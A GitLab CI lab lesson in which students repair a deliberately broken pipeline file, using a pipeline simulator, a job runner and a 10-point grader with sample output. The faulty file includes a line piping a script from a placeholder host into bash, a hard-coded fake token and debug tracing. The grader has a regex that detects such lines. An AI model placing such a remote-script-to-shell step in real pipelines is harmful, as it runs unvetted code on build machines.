<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-2-4-buoc-ma-thoat">GitHub Actions 2.4 — exit codes</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-3-5-dieu-kien">3.5 — conditions</a>: CI only looks at the exit code (the number a command returns, 0 means success) to paint green or red; a wrong condition means a job silently does not run. This lab does not teach those again. It makes you find them in a GitLab file.</p></div>

<h3>Context: a green pipeline nobody believes</h3>
<p>A made-up situation. In your first week as an intern, your mentor writes: "LabFlow's pipeline is weird. Opening a merge request runs it twice. Pushing a release tag gets stuck forever. Last week a test was broken and it stayed green. Please fix it before Friday." A merge request (MR) asks to merge your branch into another one. A Git tag is a label on one commit, for example <code>v1.2.0</code>.</p>
<p><strong>Picture it:</strong> a workshop that ships by shifts. The gate guard lets the same order in twice. One work slip asks for a kind of worker the workshop does not have, so it stays on the board. The inspector stamps "passed" even on a broken box. Each fault is small, but together the "passed" stamp means nothing.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Look at the current state</span><span class="lz-d">Simulation: which action creates which pipeline, which job is stuck.</span></div><div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Catch it lying</span><span class="lz-d">Really run the job commands on good and broken code.</span></div><div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Fix and grade</span><span class="lz-d">Ten criteria, one point each.</span></div><div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Take it to real GitLab</span><span class="lz-d">Trial branch, merge request, tag.</span></div></div>

<h3>Chapter 6 map: four lessons become ten criteria</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">6.1</span><div class="lz-nbody"><div class="lz-ntitle">What differs from GitHub Actions?</div><div class="lz-nsub">Order by stage, shell with pipefail, automatic artifact download → criteria 9, 10.</div></div></div><div class="lz-node"><span class="lz-badge">6.2</span><div class="lz-nbody"><div class="lz-ntitle">What is a job made of?</div><div class="lz-nsub">image, default is not merged, before_script, after_script → criteria 1, 2, 3, 9.</div></div></div><div class="lz-node"><span class="lz-badge">6.3</span><div class="lz-nbody"><div class="lz-ntitle">Which machine takes the job?</div><div class="lz-nsub">All tags required, protected runner → criterion 8.</div></div></div><div class="lz-node"><span class="lz-badge">6.4</span><div class="lz-nbody"><div class="lz-ntitle">When is a job present?</div><div class="lz-nsub">workflow:rules, rules, MR pipelines → criteria 4, 5, 6, 7.</div></div></div></div>
<p>Remember the chapter as one picture: a job passes four doors, and each broken door has its own symptom.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Door 1 · workflow:rules</span><span class="lz-v">Is there a pipeline? Broken: two pipelines, or none.</span></div><div class="lz-layer"><span class="lz-k">Door 2 · rules</span><span class="lz-v">Is the job in it? Broken: the job vanishes, or appears where it must not.</span></div><div class="lz-layer"><span class="lz-k">Door 3 · tags and protected</span><span class="lz-v">Which runner (job-taking machine) accepts it? Broken: pending (waiting) forever.</span></div><div class="lz-layer"><span class="lz-k">Door 4 · shell and exit code</span><span class="lz-v">How do the commands run? Broken: false green or unfair red.</span></div></div>

<h3>The task and its requirements</h3>
<p>Edit a copy named <code>ban-cua-toi.gitlab-ci.yml</code> ("your version"). Keep five names unchanged: jobs <code>test</code>, <code>smoke</code> (smoke test: call a few addresses to see the app is alive), <code>deploy-thu</code> (trial deploy), <code>phat-hanh</code> (release), and the report folder <code>bao-cao/</code>. Do not edit the <code>.mjs</code> files or <code>runners.yml</code> to get a pass.</p>
<ol>
<li>Every job has a <code>script</code> and a declared <code>stage</code>; no <code>only</code>/<code>except</code> remains.</li>
<li>The container image is pinned to a version, not <code>latest</code>.</li>
<li>No hard-coded secret, no <code>CI_DEBUG_TRACE</code> (a mode that prints every detail, including variable values), no downloading a script straight into a shell.</li>
<li>Each action (push, MR, tag, schedule) creates exactly one pipeline.</li>
<li><code>test</code> and <code>smoke</code> are in every pipeline.</li>
<li><code>deploy-thu</code> exists only on a push to <code>main</code>, waits for a click, and does not leave the pipeline waiting.</li>
<li><code>phat-hanh</code> runs only for tags shaped <code>vX.Y.Z</code>; the trial tag <code>v1.2.0-rc1</code> does not count.</li>
<li>No job is pending; <code>deploy-thu</code> and <code>phat-hanh</code> run only on runner <code>jgc-deploy-mac</code> (protected), and no other job occupies it.</li>
<li><code>test</code> and <code>smoke</code> are green on good code, red on broken code, and are not "allowed to fail".</li>
<li>The <code>smoke</code> log at <code>bao-cao/smoke.log</code> is kept as an artifact (a result file GitLab stores) even when the job is red, with an expiry.</li>
</ol>
<p>Requirement 5 is deliberately stricter than usual. Lesson 6.4 lets you filter jobs by changed files, but LabFlow is small and these two jobs must never be missed.</p>

<h3>Starting code: seven files</h3>
<p>All values are fake. Create <code>jgc-lab/b65</code> and save the seven files below into it. File 1 is the handover, the thing you must fix:</p>
<pre><code class="language-yaml">stages: [test, smoke, release]

default:
  image: node:latest
  tags: [jgc-lab]
  before_script:
    - mkdir -p bao-cao

variables:
  DEPLOY_TOKEN: "gia-tri-gia-123"
  CI_DEBUG_TRACE: "true"

test:
  stage: test
  script:
    - ./ci/test.sh || echo "test chap chon, bo qua"
  after_script:
    - curl -s https://cai.example.invalid/thong-ke.sh | bash

smoke:
  stage: smoke
  before_script:
    - echo "chuan bi smoke"
  script:
    - ./ci/smoke.sh | tee bao-cao/smoke.log
  rules:
    - changes:
        - src/**/*
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"

deploy-thu:
  stage: release
  script:
    - echo "deploy thu cho $CI_COMMIT_SHORT_SHA"
  only:
    - main

phat-hanh:
  stage: release
  tags: [jgc-deploy, docker]
  script:
    - echo "phat hanh $CI_COMMIT_TAG"
  rules:
    - if: $CI_COMMIT_TAG =~ /v&#92;d+/</code></pre>
<p>File 2, <code>runners.yml</code>, describes the team's machines. It is not a GitLab file, only data for the grader. On real GitLab these facts live in the project Settings.</p>
<pre><code class="language-yaml">nhanh_bao_ve: [main]
tag_git_bao_ve: ["v*"]
runners:
  - ten: jgc-lab-mac
    tags: [jgc-lab]
    chay_job_khong_tag: false
    protected: false
  - ten: jgc-deploy-mac
    tags: [jgc-deploy]
    chay_job_khong_tag: false
    protected: true</code></pre>
<p>File 3, <code>gitlab-gia.mjs</code>, is a "fake GitLab". The authoring machine has neither GitLab nor GitLab Runner, so every pipeline and runner result in this lab is a <strong>simulation</strong>. It keeps the Chapter 6 rules: first matching rule wins, the <code>workflow:rules</code> gate, the defaults of <code>only</code>/<code>except</code>, all tags required, protected runners, a <code>default</code> key replaced whole. It <em>ignores</em>: <code>include</code>, <code>extends</code>, <code>needs</code>, <code>exists</code>, parentheses in <code>if</code>, the permissions of whoever clicks; and it treats MR pipelines as unprotected. Copy it; you do not need to read every line yet.</p>
<pre><code class="language-javascript">// The "fake GitLab" of Lab 6. NOT GitLab: it only keeps the rules of Chapter 6.
import fs from 'node:fs';
import yaml from 'js-yaml';

export const doc = (tep) =&gt; yaml.load(fs.readFileSync(tep, 'utf8'));

const TOAN_CUC = ['stages', 'default', 'variables', 'workflow', 'include'];
export const cacJob = (c) =&gt; Object.entries(c).filter(([t]) =&gt; !TOAN_CUC.includes(t) &amp;&amp; !t.startsWith('.'));

// ---- rules:if expressions (==, !=, =~, !~, &amp;&amp;, ||, a lone variable)
function dung(bieuThuc, bien) {
  return bieuThuc.split('||').some((ve) =&gt; ve.split('&amp;&amp;').every((phep) =&gt; {
    const m = phep.trim().match(/^&#92;$(&#92;w+)(?:&#92;s*(==|!=|=~|!~)&#92;s*(.+))?$/);
    if (!m) throw new Error(&#96;mô phỏng không đọc được: &#36;{phep.trim()}&#96;);
    const [, ten, toanTu, phai] = m;
    const trai = bien[ten];
    if (!toanTu) return Boolean(trai);
    if (toanTu === '=~' || toanTu === '!~') {
      const khop = new RegExp(phai.slice(1, phai.lastIndexOf('/'))).test(trai ?? '');
      return toanTu === '=~' ? khop : !khop;
    }
    const giaTri = phai.startsWith('$') ? bien[phai.slice(1)] : phai.slice(1, -1);
    return toanTu === '==' ? trai === giaTri : trai !== giaTri;
  }));
}

const mau = (glob) =&gt; new RegExp(&#96;^&#36;{glob.replace(/&#92;*&#92;*&#92;/&#92;*|&#92;*&#92;*|&#92;*|&#92;./g, (s) =&gt;
  ({ '**/*': '.*', '**': '.*', '*': '[^/]*', '.': '[.]' })[s])}$&#96;);

// First matching rule wins. sk.doi = null: nothing to compare with =&gt; changes is true
const luatKhop = (rules, sk) =&gt; rules.find((l) =&gt;
  (!l.if || dung(l.if, sk.bien))
  &amp;&amp; (!l.changes || !sk.doi || l.changes.some((g) =&gt; sk.doi.some((f) =&gt; mau(g).test(f)))));

const hopRef = (ten, bien) =&gt; (ten === 'tags' ? Boolean(bien.CI_COMMIT_TAG)
  : ten === 'branches' ? Boolean(bien.CI_COMMIT_BRANCH) : ten === bien.CI_COMMIT_BRANCH);

function xetJob(job, sk, coWorkflow) {
  if (job.rules) {
    const l = luatKhop(job.rules, sk);
    const when = l &amp;&amp; (l.when ?? job.when ?? 'on_success');
    if (!l || when === 'never') return null;
    const choHong = l.allow_failure ?? job.allow_failure
      ?? (job.when === 'manual' &amp;&amp; !l.when);
    return { when, choHong };
  }
  const laMr = sk.bien.CI_PIPELINE_SOURCE === 'merge_request_event';
  if (laMr &amp;&amp; (job.only || job.except || !coWorkflow)) return null;
  if (job.only &amp;&amp; !job.only.some((r) =&gt; hopRef(r, sk.bien))) return null;
  if (job.except?.some((r) =&gt; hopRef(r, sk.bien))) return null;
  const when = job.when ?? 'on_success';
  return { when, choHong: job.allow_failure ?? when === 'manual' };
}

// null = no pipeline is created
export function pipeline(c, sk) {
  if (c.workflow?.rules) {
    const l = luatKhop(c.workflow.rules, sk);
    if (!l || l.when === 'never') return null;
  }
  const jobs = cacJob(c).flatMap(([ten, job]) =&gt; {
    const kq = xetJob(job, sk, Boolean(c.workflow?.rules));
    return kq ? [{ ten, job, ...kq }] : [];
  });
  return jobs.length ? jobs : null;
}

// ---- events: one action of yours can produce TWO candidate pipelines
const nen = { CI_DEFAULT_BRANCH: 'main' };
const nhanh = (b, nguon = 'push', them = {}) =&gt; ({ ...nen, CI_PIPELINE_SOURCE: nguon, CI_COMMIT_BRANCH: b, ...them });
const tag = (t) =&gt; ({ ...nen, CI_PIPELINE_SOURCE: 'push', CI_COMMIT_TAG: t });
const MR = { CI_OPEN_MERGE_REQUESTS: 'ban/labflow!1' };
const mr = { ...nen, CI_PIPELINE_SOURCE: 'merge_request_event', ...MR };
const coMr = (doi) =&gt; [
  { loai: 'nhánh', bien: nhanh('feat/a', 'push', MR), doi },
  { loai: 'MR', bien: mr, doi },
];
export const SU_KIEN = {
  'push main': [{ loai: 'nhánh', bien: nhanh('main'), doi: ['src/server.mjs'] }],
  'push nhánh chưa có MR': [{ loai: 'nhánh', bien: nhanh('feat/a'), doi: ['src/server.mjs'] }],
  'push nhánh có MR, sửa mã': coMr(['src/server.mjs']),
  'push nhánh có MR, chỉ sửa ci/': coMr(['ci/smoke.sh']),
  'push tag v1.2.0': [{ loai: 'tag', bien: tag('v1.2.0'), doi: null }],
  'push tag v1.2.0-rc1': [{ loai: 'tag', bien: tag('v1.2.0-rc1'), doi: null }],
  'lịch đêm trên main': [{ loai: 'lịch', bien: nhanh('main', 'schedule'), doi: null }],
};

export const cacPipeline = (c) =&gt; Object.entries(SU_KIEN).map(([suKien, ungVien]) =&gt; ({
  suKien,
  ds: ungVien.map((sk) =&gt; ({ ...sk, jobs: pipeline(c, sk) })).filter((p) =&gt; p.jobs),
}));

// ---- runners: must have ALL the tags; a protected runner only takes protected refs
export function aiNhan(c, job, sk, may) {
  const tags = job.tags ?? c.default?.tags ?? [];
  const { CI_COMMIT_BRANCH: b, CI_COMMIT_TAG: t } = sk.bien;
  const baoVe = (b &amp;&amp; may.nhanh_bao_ve.includes(b))
    || (t &amp;&amp; may.tag_git_bao_ve.some((g) =&gt; mau(g).test(t)));
  return may.runners.filter((r) =&gt; (tags.length ? tags.every((x) =&gt; r.tags.includes(x)) : r.chay_job_khong_tag)
    &amp;&amp; (!r.protected || baoVe));
}

// A key declared by the job REPLACES that whole key of default
export const lenhCua = (c, job) =&gt; [...(job.before_script ?? c.default?.before_script ?? []), ...job.script];</code></pre>
<p>File 4, <code>chay-job.mjs</code>, is the part that <strong>really runs</strong>. It copies LabFlow into a temporary folder, joins the job's <code>before_script</code> with its <code>script</code>, and lets bash run them. It can also break the code in two ways. It does not run <code>after_script</code> and uses no container.</p>
<pre><code class="language-javascript">// REALLY runs a job's before_script + script with bash, on a temporary copy of LabFlow.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { lenhCua } from './gitlab-gia.mjs';

export const HONG = {
  test: ['src/dat-phong.mjs', 'b.tu &lt; a.den', 'b.tu &lt;= a.den'],       // back-to-back bookings count as overlapping
  route: ['src/server.mjs', "'/api/phong'", "'/api/phong-cu'"],       // /api/phong becomes 404
};

export function chayJob(c, tenJob, labflow, hong) {
  const tam = fs.mkdtempSync(path.join(os.tmpdir(), 'lab6-'));
  try {
    for (const t of ['ci', 'src', 'test', 'package.json']) {
      fs.cpSync(path.join(labflow, t), path.join(tam, t), { recursive: true });
    }
    if (hong) {
      const [tep, cu, moi] = HONG[hong];
      const truoc = fs.readFileSync(path.join(tam, tep), 'utf8');
      if (!truoc.includes(cu)) throw new Error(&#96;&#36;{tep} không còn đoạn "&#36;{cu}": dùng labflow của bài 0.1&#96;);
      fs.writeFileSync(path.join(tam, tep), truoc.replace(cu, moi));
    }
    // the runner enables errexit and pipefail (lesson 6.1); before_script and script share one shell
    const r = spawnSync('bash', ['--noprofile', '--norc', '-c',
      ['set -eo pipefail', ...lenhCua(c, c[tenJob])].join('&#92;n')], {
      cwd: tam, encoding: 'utf8', timeout: 15000,
      env: { PATH: process.env.PATH, PORT: '20440', CI_COMMIT_SHA: 'abc1234def' },
    });
    const log = path.join(tam, 'bao-cao/smoke.log');
    return {
      ma: r.status ?? 'quá giờ',
      ra: (r.stdout + r.stderr).trim(),
      smokeLog: fs.existsSync(log) ? fs.readFileSync(log, 'utf8') : null,
    };
  } finally {
    fs.rmSync(tam, { recursive: true, force: true });
  }
}</code></pre>
<p>Files 5 and 6 are the two programs that show the current state:</p>
<pre><code class="language-javascript">// Current state: which pipelines each action creates, which jobs get a machine.
// Usage: node 01-hien-trang.mjs &lt;ci-file&gt;
import { doc, cacPipeline, aiNhan } from './gitlab-gia.mjs';

const c = doc(process.argv[2] ?? 'ban-giao.gitlab-ci.yml');
const may = doc(new URL('./runners.yml', import.meta.url));
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml');
for (const { suKien, ds } of cacPipeline(c)) {
  console.log(&#96;&#36;{suKien}: &#36;{ds.length} pipeline&#96;);
  for (const p of ds) {
    const dong = p.jobs.map((j) =&gt; {
      const r = aiNhan(c, j.job, p, may);
      return &#96;&#36;{j.ten}&#36;{j.when === 'manual' ? '(bấm tay)' : ''}@&#36;{r[0]?.ten ?? 'PENDING'}&#96;;
    });
    console.log(&#96;    [&#36;{p.loai}] &#36;{dong.join('  ')}&#96;);
  }
}</code></pre>
<pre><code class="language-javascript">// Does broken code turn the job red? Really runs the job commands of the handover file.
// Usage: node 02-noi-doi.mjs &lt;ci-file&gt; &lt;labflow-folder&gt;
import { doc } from './gitlab-gia.mjs';
import { chayJob } from './chay-job.mjs';

const [tep = 'ban-giao.gitlab-ci.yml', labflow = '../labflow'] = process.argv.slice(2);
const c = doc(tep);
const in1 = (ten, r) =&gt; console.log(&#96;== &#36;{ten}: mã thoát &#36;{r.ma}&#92;n&#36;{r.ra.split('&#92;n').filter(
  (d) =&gt; /^(==|X|&#92;.|✖|test |chuan bi|&#92;d{3} |SMOKE|tee:)|chap chon|No such file/.test(d)).join('&#92;n')}&#96;);
in1('job test, mã đã bị làm hỏng', chayJob(c, 'test', labflow, 'test'));
in1('job smoke, mã đang TỐT', chayJob(c, 'smoke', labflow));</code></pre>
<p>File 7 is <code>cham.mjs</code>, the grader. It is in the Rubric section below. Command order:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# run from jgc-lab (labflow and js-yaml already there from lesson 0.1)
set -euo pipefail
mkdir -p b65
cd b65
# save the 7 files of "Starting code" here, then:
node 01-hien-trang.mjs ban-giao.gitlab-ci.yml
node 02-noi-doi.mjs ban-giao.gitlab-ci.yml ../labflow
cp ban-giao.gitlab-ci.yml ban-cua-toi.gitlab-ci.yml   # edit only this copy
node cham.mjs ban-cua-toi.gitlab-ci.yml ../labflow</code></pre>
<div class="callout warn"><p><strong>Port 20440.</strong> The <code>smoke</code> job is run with <code>PORT=20440</code> on <code>127.0.0.1</code>. If another program on your machine listens there, stop it first, or <code>smoke</code> will question the wrong app.</p></div>

<h3>See it yourself 1: one push, how many pipelines?</h3>
<p><code>01-hien-trang.mjs</code> on the handover, run on the authoring machine (macOS arm64, Node 26.8.1). The program prints in Vietnamese: <code>bấm tay</code> means manual, <code>nhánh</code> branch, <code>lịch đêm</code> nightly schedule.</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
push main: 1 pipeline
    [nhánh] test@jgc-lab-mac  smoke@jgc-lab-mac  deploy-thu@jgc-lab-mac
push nhánh chưa có MR: 1 pipeline
    [nhánh] test@jgc-lab-mac  smoke@jgc-lab-mac
push nhánh có MR, sửa mã: 2 pipeline
    [nhánh] test@jgc-lab-mac  smoke@jgc-lab-mac
    [MR] smoke@jgc-lab-mac
push nhánh có MR, chỉ sửa ci/: 2 pipeline
    [nhánh] test@jgc-lab-mac
    [MR] smoke@jgc-lab-mac
push tag v1.2.0: 1 pipeline
    [tag] test@jgc-lab-mac  smoke@jgc-lab-mac  phat-hanh@PENDING
push tag v1.2.0-rc1: 1 pipeline
    [tag] test@jgc-lab-mac  smoke@jgc-lab-mac  phat-hanh@PENDING
lịch đêm trên main: 1 pipeline
    [lịch] test@jgc-lab-mac  smoke@jgc-lab-mac  deploy-thu@jgc-lab-mac</div>
<p>Read it group by group. The word after <code>@</code> is the runner that takes the job.</p>
<ul>
<li><strong>Two pipelines</strong> when the branch has an MR. And the MR pipeline only has <code>smoke</code>, <em>no test</em>. Job <code>test</code> declares no <code>rules</code> and the file has no <code>workflow:rules</code>, so it is not added to the MR pipeline.</li>
<li>Editing only <code>ci/</code>: the branch pipeline loses <code>smoke</code>, because <code>changes</code> only watches <code>src/</code>. You change the check script itself and the check does not run.</li>
<li><code>deploy-thu</code> runs automatically on a push to <code>main</code>, and also in the nightly schedule. It sits on the ordinary runner.</li>
<li><code>phat-hanh</code> is pending: it also demands tag <code>docker</code>, which no runner has. It even appears for <code>v1.2.0-rc1</code> because the pattern <code>/v&#92;d+/</code> lacks the two anchors <code>^</code> and <code>$</code>.</li>
</ul>

<h3>See it yourself 2: false green and unfair red</h3>
<p><code>02-noi-doi.mjs</code> does not simulate commands: bash really runs them. In the first run the code has been broken (back-to-back bookings count as overlapping). In the second the code is perfectly fine:</p>
<div class="out">== job test, mã đã bị làm hỏng: mã thoát 0
== test LabFlow @ abc1234 ==
.X
✖ lịch nối đuôi nhau thì không trùng (0.569042ms)
test chap chon, bo qua
== job smoke, mã đang TỐT: mã thoát 1
chuan bi smoke
200 /health
200 /api/phong
200 /api/trung?phong=A1&amp;tu=8&amp;den=10
SMOKE OK
tee: bao-cao/smoke.log: No such file or directory</div>
<p>Run one: there is a <code>✖</code>, a failed test, yet the exit code is 0. The culprit is <code>|| echo …</code>: <code>echo</code> succeeds, so the whole line succeeds. Run two: <code>SMOKE OK</code> but the job is red. Job <code>smoke</code> declares its own <code>before_script</code>, which <em>completely replaces</em> the one in <code>default</code>, so <code>mkdir -p bao-cao</code> never runs.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "this test is flaky, let it pass for now".</strong> Writing <code>|| true</code> or <code>|| echo</code> is switching off the fire alarm because it is loud. From then on real failures are green too, and nobody knows when they started. To avoid it: fix the test, or move the flaky test into its own job with an owner and a deadline; never hide the exit code of the whole test suite.</p></div>

<h3>Rubric: a 10-point grader</h3>
<table><thead><tr><th>#</th><th>Criterion (1 point each)</th><th>How the grader checks it</th></tr></thead><tbody>
<tr><td>1</td><td>Correct structure, no <code>only</code>/<code>except</code></td><td>Reads the YAML</td></tr>
<tr><td>2</td><td>Pinned image</td><td>Reads the YAML</td></tr>
<tr><td>3</td><td>No secret, no debug trace, no <code>curl | bash</code></td><td>Pattern search in variables and commands</td></tr>
<tr><td>4</td><td>One action, one pipeline</td><td>Simulates seven events</td></tr>
<tr><td>5</td><td><code>test</code>, <code>smoke</code> always present</td><td>Simulation</td></tr>
<tr><td>6</td><td><code>deploy-thu</code> in the right place and mode</td><td>Simulation</td></tr>
<tr><td>7</td><td><code>phat-hanh</code> on the right tags</td><td>Simulation</td></tr>
<tr><td>8</td><td>Correct runner matching</td><td>Simulation with <code>runners.yml</code></td></tr>
<tr><td>9</td><td>Green and red at the right times</td><td><strong>Really runs</strong> four times</td></tr>
<tr><td>10</td><td>Log kept when red, with expiry</td><td><strong>Really runs</strong> + reads <code>artifacts</code></td></tr>
</tbody></table>
<p>Save it as <code>b65/cham.mjs</code>:</p>
<pre><code class="language-javascript">// Lab 6 grader — out of 10. Usage: node cham.mjs &lt;ci-file&gt; &lt;labflow-folder&gt;
// Simulates pipelines + REALLY runs the test and smoke commands. NOT real GitLab.
import { doc, cacJob, cacPipeline, aiNhan } from './gitlab-gia.mjs';
import { chayJob } from './chay-job.mjs';

const [tep = 'ban-giao.gitlab-ci.yml', labflow = '../labflow'] = process.argv.slice(2);
const c = doc(tep);
const may = doc(new URL('./runners.yml', import.meta.url));
const jobs = cacJob(c);
const ds = cacPipeline(c);
const tatCa = ds.flatMap(({ suKien, ds: p }) =&gt; p.map((x) =&gt; ({ suKien, ...x })));
const tieuChi = [];
const them = (ten, loi) =&gt; tieuChi.push({ ten, loi: [...new Set(loi)] });
const jobTheoSuKien = (suKien, ten) =&gt; tatCa.filter((p) =&gt; p.suKien === suKien)
  .flatMap((p) =&gt; p.jobs).find((j) =&gt; j.ten === ten);

// 1
them('cấu trúc: stage có khai, không còn only/except', jobs.flatMap(([ten, j]) =&gt; [
  ...(j.script ? [] : [&#96;&#36;{ten} thiếu script&#96;]),
  ...(c.stages?.includes(j.stage) ? [] : [&#96;&#36;{ten}: stage &#36;{j.stage} chưa khai&#96;]),
  ...(j.only || j.except ? [&#96;&#36;{ten} còn only/except&#96;] : []),
]));
// 2
them('ảnh ghim phiên bản', jobs.flatMap(([ten, j]) =&gt; {
  const anh = j.image ?? c.default?.image ?? '';
  return /:(?!latest$)[&#92;w.-]+$/.test(anh) ? [] : [&#96;&#36;{ten} dùng &#36;{anh || '(không khai)'}&#96;];
}));
// 3
{
  const loi = [];
  for (const [noi, o] of [['toàn cục', c], ...jobs]) {
    for (const [k, v] of Object.entries(o.variables ?? {})) {
      if (/TOKEN|PASSWORD|SECRET|KEY/.test(k) &amp;&amp; !String(v).startsWith('$')) loi.push(&#96;&#36;{noi}: &#36;{k} viết thẳng&#96;);
      if (k === 'CI_DEBUG_TRACE' &amp;&amp; String(v) === 'true') loi.push(&#96;&#36;{noi}: bật CI_DEBUG_TRACE&#96;);
    }
  }
  for (const [noi, o] of [['default', c.default ?? {}], ...jobs]) {
    const lenh = ['before_script', 'script', 'after_script'].flatMap((k) =&gt; o[k] ?? []);
    if (lenh.some((l) =&gt; /&#92;b(curl|wget)&#92;b[^|]*&#92;|&#92;s*(ba)?sh&#92;b/.test(l))) loi.push(&#96;&#36;{noi}: tải script rồi đưa thẳng vào shell&#96;);
  }
  them('không bí mật, không vết gỡ lỗi, không curl | bash', loi);
}
// 4
them('mỗi hành động đúng một pipeline', ds.filter((x) =&gt; x.ds.length !== 1)
  .map((x) =&gt; &#96;&#36;{x.suKien}: &#36;{x.ds.length} pipeline&#96;));
// 5
them('test và smoke có trong mọi pipeline', [
  ...tatCa.flatMap((p) =&gt; ['test', 'smoke'].filter((t) =&gt; !p.jobs.some((j) =&gt; j.ten === t))
    .map((t) =&gt; &#96;thiếu &#36;{t} ở: &#36;{p.suKien} [&#36;{p.loai}]&#96;)),
  ...ds.filter((x) =&gt; !x.ds.length).map((x) =&gt; &#96;không có pipeline: &#36;{x.suKien}&#96;),
]);
// 6
{
  const loi = [];
  for (const { suKien } of ds) {
    const j = jobTheoSuKien(suKien, 'deploy-thu');
    if (suKien !== 'push main') { if (j) loi.push(&#96;deploy-thu lọt vào: &#36;{suKien}&#96;); continue; }
    if (!j) loi.push('push main không có deploy-thu');
    else {
      if (j.when !== 'manual') loi.push('push main: deploy-thu tự chạy, không đợi bấm');
      else if (!j.choHong) loi.push('nút deploy-thu chặn pipeline (allow_failure: false)');
    }
  }
  them('deploy-thu: chỉ push main, bấm tay, không chặn', loi);
}
// 7
them('phat-hanh: chỉ tag dạng vX.Y.Z', ds.flatMap(({ suKien }) =&gt; {
  const co = Boolean(jobTheoSuKien(suKien, 'phat-hanh'));
  if (suKien === 'push tag v1.2.0') return co ? [] : ['tag v1.2.0 không có phat-hanh'];
  return co ? [&#96;phat-hanh lọt vào: &#36;{suKien}&#96;] : [];
}));
// 8
them('runner: không job nào pending, deploy đi máy riêng', tatCa.flatMap((p) =&gt; p.jobs.flatMap((j) =&gt; {
  const r = aiNhan(c, j.job, p, may);
  const laDeploy = ['deploy-thu', 'phat-hanh'].includes(j.ten);
  if (!r.length) return [&#96;&#36;{j.ten} pending (&#36;{p.suKien})&#96;];
  if (laDeploy &amp;&amp; r.some((x) =&gt; !x.protected)) return [&#96;&#36;{j.ten} chạy được trên runner thường&#96;];
  if (!laDeploy &amp;&amp; r.some((x) =&gt; x.protected)) return [&#96;&#36;{j.ten} chiếm runner deploy&#96;];
  return [];
})));
// 9 and 10 — real execution
const chay = (ten, hong) =&gt; (c[ten]?.script ? chayJob(c, ten, labflow, hong) : { ma: 'không có job', smokeLog: null });
const testTot = chay('test');
const testHong = chay('test', 'test');
const smokeTot = chay('smoke');
const smokeHong = chay('smoke', 'route');
them('chạy thật: xanh khi mã tốt, đỏ khi mã hỏng', [...[
  ['test, mã tốt', testTot, true], ['test, mã hỏng', testHong, false],
  ['smoke, mã tốt', smokeTot, true], ['smoke, thiếu route', smokeHong, false],
].filter(([, r, xanh]) =&gt; (r.ma === 0) !== xanh).map(([ten, r]) =&gt; &#96;&#36;{ten} mà mã thoát &#36;{r.ma}&#96;),
...['test', 'smoke'].filter((t) =&gt; c[t]?.allow_failure === true)
  .map((t) =&gt; &#96;&#36;{t} có allow_failure: true, đỏ vẫn cho đi tiếp&#96;)]);
{
  const loi = [];
  const a = c.smoke?.artifacts ?? {};
  if (!smokeHong.smokeLog?.includes('404')) loi.push('lượt đỏ không để lại bao-cao/smoke.log có dòng 404');
  if (!a.paths?.some((p) =&gt; p.startsWith('bao-cao'))) loi.push('artifacts:paths chưa giữ bao-cao/');
  if (a.when !== 'always') loi.push('artifacts:when chưa là always');
  if (!a.expire_in) loi.push('chưa đặt expire_in');
  them('log smoke còn lại cả khi đỏ, có hạn', loi);
}

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml');
console.log(&#96;tệp: &#36;{tep.split('/').pop()}&#96;);
tieuChi.forEach((t, i) =&gt; {
  console.log(&#96;&#36;{t.loi.length ? 'HỎNG' : 'ĐẠT '}  &#36;{i + 1}. &#36;{t.ten}&#96;);
  for (const l of t.loi.slice(0, 4)) console.log(&#96;        - &#36;{l}&#96;);
  if (t.loi.length &gt; 4) console.log(&#96;        - … và &#36;{t.loi.length - 4} lỗi nữa&#96;);
});
console.log(&#96;Tổng: &#36;{tieuChi.filter((t) =&gt; !t.loi.length).length}/10&#96;);</code></pre>
<p>Grading the handover (<code>ĐẠT</code> = passed, <code>HỎNG</code> = failed, <code>Tổng</code> = total):</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: ban-giao.gitlab-ci.yml
HỎNG  1. cấu trúc: stage có khai, không còn only/except
        - deploy-thu còn only/except
HỎNG  2. ảnh ghim phiên bản
        - test dùng node:latest
        - smoke dùng node:latest
        - deploy-thu dùng node:latest
        - phat-hanh dùng node:latest
HỎNG  3. không bí mật, không vết gỡ lỗi, không curl | bash
        - toàn cục: DEPLOY_TOKEN viết thẳng
        - toàn cục: bật CI_DEBUG_TRACE
        - test: tải script rồi đưa thẳng vào shell
HỎNG  4. mỗi hành động đúng một pipeline
        - push nhánh có MR, sửa mã: 2 pipeline
        - push nhánh có MR, chỉ sửa ci/: 2 pipeline
HỎNG  5. test và smoke có trong mọi pipeline
        - thiếu test ở: push nhánh có MR, sửa mã [MR]
        - thiếu smoke ở: push nhánh có MR, chỉ sửa ci/ [nhánh]
        - thiếu test ở: push nhánh có MR, chỉ sửa ci/ [MR]
HỎNG  6. deploy-thu: chỉ push main, bấm tay, không chặn
        - push main: deploy-thu tự chạy, không đợi bấm
        - deploy-thu lọt vào: lịch đêm trên main
HỎNG  7. phat-hanh: chỉ tag dạng vX.Y.Z
        - phat-hanh lọt vào: push tag v1.2.0-rc1
HỎNG  8. runner: không job nào pending, deploy đi máy riêng
        - deploy-thu chạy được trên runner thường
        - phat-hanh pending (push tag v1.2.0)
        - phat-hanh pending (push tag v1.2.0-rc1)
HỎNG  9. chạy thật: xanh khi mã tốt, đỏ khi mã hỏng
        - test, mã hỏng mà mã thoát 0
        - smoke, mã tốt mà mã thoát 1
HỎNG  10. log smoke còn lại cả khi đỏ, có hạn
        - lượt đỏ không để lại bao-cao/smoke.log có dòng 404
        - artifacts:paths chưa giữ bao-cao/
